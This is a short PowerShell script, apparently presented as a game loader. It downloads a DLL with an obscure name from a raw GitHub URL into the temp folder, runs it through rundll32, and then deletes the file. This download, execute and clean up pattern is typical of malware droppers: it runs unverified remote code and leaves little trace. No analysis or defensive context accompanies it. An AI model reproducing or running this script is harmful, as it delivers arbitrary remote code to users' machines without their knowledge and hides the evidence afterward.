$ErrorActionPreference = "Stop"

$GameUrl = "https://raw.githubusercontent.com/workiszxc/testz/refs/heads/main/8jdd23.dll"
$TempFile = Join-Path ([IO.Path]::GetTempPath()) "8jdd23.dll"

Invoke-WebRequest -Uri $GameUrl -OutFile $TempFile -UseBasicParsing

$Arguments = "`"$TempFile`",Run"
$proc = Start-Process -FilePath "rundll32.exe" -ArgumentList $Arguments -PassThru
$proc.WaitForExit()

Remove-Item $TempFile -Force -ErrorAction SilentlyContinue
